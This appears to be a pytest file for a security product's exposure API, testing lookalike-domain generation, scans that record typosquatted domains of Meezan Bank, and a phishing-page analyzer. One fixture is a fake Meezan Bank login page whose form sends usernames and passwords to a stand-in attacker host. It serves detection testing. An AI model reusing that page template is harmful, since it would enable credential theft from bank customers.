"""Exposure API routes, with the DNS resolver and page fetcher replaced by fakes."""

import pytest

from koopa.core.models.enums import Role
from koopa.modules.exposure.api import get_page_fetcher, get_resolver
from koopa.modules.exposure.page import FakeFetcher
from koopa.modules.exposure.resolver import FakeResolver

ZONES = {
    "meezanbnak.com": {"A": ["198.51.100.7"], "MX": ["mx.meezanbnak.com"]},
    "meezanbank-secure.com": {"A": ["198.51.100.9"]},
}
PHISH = """<html><head><title>Meezan Bank Internet Banking</title></head><body>
<form action="https://drop.evil.top/p.php" method="post">
<input name="username"><input type="password" name="password"></form></body></html>"""


@pytest.fixture
def fakes(app):
    resolver = FakeResolver(ZONES)
    fetcher = FakeFetcher(
        {
            "https://meezan-verify.top/login": PHISH,
            "https://blog.example/": "<html><title>Recipes</title><p>rice</p></html>",
        }
    )
    app.dependency_overrides[get_resolver] = lambda: resolver
    app.dependency_overrides[get_page_fetcher] = lambda: fetcher
    yield resolver, fetcher
    app.dependency_overrides.clear()


async def add_assets(client):
    for a in (
        {"type": "domain", "value": "meezanbank.com", "criticality": 5},
        {"type": "brand", "value": "Meezan Bank", "attributes": {"aliases": ["Meezan"]}},
    ):
        assert (await client.post("/v1/assets", json=a)).status_code == 201


async def test_permutations_preview(client, make_client):
    viewer = await make_client(Role.VIEWER, slug=client.slug)
    r = await viewer.post(
        "/v1/exposure/permutations",
        json={"domain": "MeezanBank.com.pk", "max_candidates": 50, "fuzzers": ["tld-swap"]},
    )
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["count"] == len(body["candidates"]) <= 50
    assert body["by_type"] == {"tld-swap": body["count"]}
    assert {"domain": "meezanbank.pk", "unicode": None, "kind": "tld-swap"} in body["candidates"]

    full = (await viewer.post("/v1/exposure/permutations", json={"domain": "hbl.com"})).json()
    assert full["count"] <= 500 and len(full["by_type"]) > 10

    bad = await viewer.post("/v1/exposure/permutations", json={"domain": "not a domain"})
    assert bad.status_code == 422
    bad = await viewer.post("/v1/exposure/permutations", json={"domain": "a.com", "fuzzers": ["x"]})
    assert bad.status_code == 422


async def test_scan_requires_admin_and_domain_assets(client, make_client, fakes):
    analyst = await make_client(Role.ANALYST, slug=client.slug)
    assert (await analyst.post("/v1/exposure/scan", json={})).status_code == 403
    r = await client.post("/v1/exposure/scan", json={})
    assert r.status_code == 422 and "domain asset" in r.json()["detail"]


async def test_scan_sync_creates_findings(client, fakes):
    resolver, _ = fakes
    await add_assets(client)
    r = await client.post(
        "/v1/exposure/scan",
        json={"mode": "sync", "fuzzers": ["transposition", "dictionary"], "max_candidates": 400},
    )
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["domains"] == 1 and body["registered"] == 2 and body["queued"] == 0
    assert body["candidates"] == len(resolver.queries)
    assert all(x["accepted"] and x["finding_id"] for x in body["results"])
    findings = (await client.get("/v1/findings?category=lookalike-domain")).json()
    titles = {f["title"] for f in findings["items"]}
    assert any("meezanbnak.com" in t for t in titles)
    assert any("meezanbank-secure.com" in t for t in titles)


async def test_scan_async_queues_events(client, fakes):
    from koopa.bus import get_redis
    from koopa.config import get_settings

    await add_assets(client)
    r = await client.post("/v1/exposure/scan", json={"fuzzers": ["transposition"]})
    assert r.status_code == 200 and r.json()["queued"] == 1
    entries = await get_redis().xrange(get_settings().raw_stream)
    mine = [f for _, f in entries if f["tenant_id"] == str(client.tenant_id)]
    assert len(mine) == 1 and "meezanbnak.com" in mine[0]["event"]


async def test_analyze_url(client, make_client, fakes):
    await add_assets(client)
    viewer = await make_client(Role.VIEWER, slug=client.slug)
    url = "https://meezan-verify.top/login"
    assert (await viewer.post("/v1/exposure/analyze-url", json={"url": url})).status_code == 403

    analyst = await make_client(Role.ANALYST, slug=client.slug)
    r = await analyst.post("/v1/exposure/analyze-url", json={"url": url})
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["is_phishing"] and body["submitted"] is None
    assert body["signals"]["credential_harvesting"] is True
    assert body["analysis"]["title"] == "Meezan Bank Internet Banking"
    assert (await client.get("/v1/findings")).json()["total"] == 0

    r = await analyst.post("/v1/exposure/analyze-url", json={"url": url, "submit": True})
    sub = r.json()["submitted"]
    assert sub["accepted"] and sub["created"] and sub["severity"] in ("high", "critical")
    f = (await client.get(f"/v1/findings/{sub['finding_id']}")).json()
    assert f["category"] == "phishing-site" and f["evidence"]["page"]["is_phishing"]

    benign = await analyst.post(
        "/v1/exposure/analyze-url", json={"url": "blog.example", "submit": True}
    )
    assert benign.status_code == 200
    assert not benign.json()["is_phishing"] and benign.json()["submitted"] is None

    down = (await analyst.post("/v1/exposure/analyze-url", json={"url": "gone.example"})).json()
    assert not down["is_phishing"] and down["analysis"]["error"]
